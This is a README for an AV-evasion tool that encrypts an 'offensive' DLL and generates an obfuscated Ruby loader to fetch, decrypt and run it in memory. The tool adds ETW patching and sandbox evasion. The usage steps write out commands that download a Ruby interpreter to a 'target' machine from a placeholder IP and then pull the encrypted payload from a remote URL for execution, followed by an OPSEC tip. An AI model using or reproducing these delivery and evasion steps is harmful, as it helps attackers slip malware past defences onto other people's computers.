### Invoke-Ruby-PeLoader.rb
--------------------------------------
'Invoke-Ruby-PeLoader' is a PE (DLL file) loader script generator that aims to bypass AV solutions such as Windows Defender.
It allows to generate an encrypted version of your offensive PE (DLL file) along with an obfuscated Ruby script that will download, decrypt and execute it in-memory.

#### FEATURES
  - Reflective PE (DLL file) injection using the 'MemoryModule' C library
  - DLL file encryption (XOR)
  - Script obfuscation (function and variable names are randomized + encoding layer)
  - ETW bypass in user-mode (patching method / EtwEventWrite function)
  - Basic sandbox detection and evasion (Terminates execution if a 'sleep acceleration' is detected)

#### USAGE
- STEP 1. Generate an encrypted version of your offensive PE (DLL file) along with an obfuscated Ruby script (that will allow to download, decrypt and execute it in-memory).  

```
Example:
--------
C:\path\ruby\bin> dir
<SNIP>
12/10/2026  07:23 PM         1,484,288 DLL-to-pack.dll
12/10/2026  07:13 PM             7,170 Invoke-Ruby-PeLoader.rb
<SNIP>
07/24/2025  04:31 PM                41 ri.bat
07/24/2025  04:31 PM               694 ridk.cmd
07/24/2025  04:31 PM               876 ridk.ps1
07/24/2025  04:31 PM            38,400 ruby.exe
07/24/2025  04:31 PM            38,400 rubyw.exe
09/07/2025  09:27 PM    <DIR>          ruby_builtin_dlls
<SNIP>

C:\path\ruby\bin ruby.exe Invoke-Ruby-PeLoader.rb .\DLL-to-pack.dll .\obfuscated-DLL-loader.rb
[+] The encrypted PE (Dll) has been created: encrypted.dll
[+] The obfuscated loader script has been created: .\obfuscated-DLL-loader.rb

```

- STEP 2. Download and execute the obfuscated DLL loader (Ruby script) on a target Windows computer
          Utilize a portable Ruby interpreter (https://rubyinstaller.org) + Fileless delivery of the encrypted DLL
```
1 - Download on a target Windows computer a portable Ruby interpreter with a good reputation as well as the 'MemoryModule.dll' and the obfuscated-DLL-loader.rb
    Example:
    PS C:\temp> wget -uri https://X.X.X.X/ruby.zip -OutFile C:\temp\ruby.zip
    PS C:\temp> tar -xf .\ruby.zip

    C:\temp\ruby\bin> dir
    <SNIP>
    09/14/2025  12:57 AM           119,808 MemoryModule.dll
    <SNIP>
    12/10/2026  07:25 PM             4,767 obfuscated-DLL-loader.rb
    07/24/2025  04:31 PM            38,400 ruby.exe
    <SNIP>

2 - Execute the script 'obfuscated-DLL-loader.rb' to download, decrypt and execute in-memory your encrypted DLL
    C:\temp\ruby\bin> ruby.exe obfuscated-DLL-loader.rb http://IP-orWebsite/encrypted.dll

```

#### OPSEC advices
- Remove all existing comments in the script (loader template) before generating your obfuscated DLL loader.
  
#### LICENSE
  - GNU General Public License v3.0

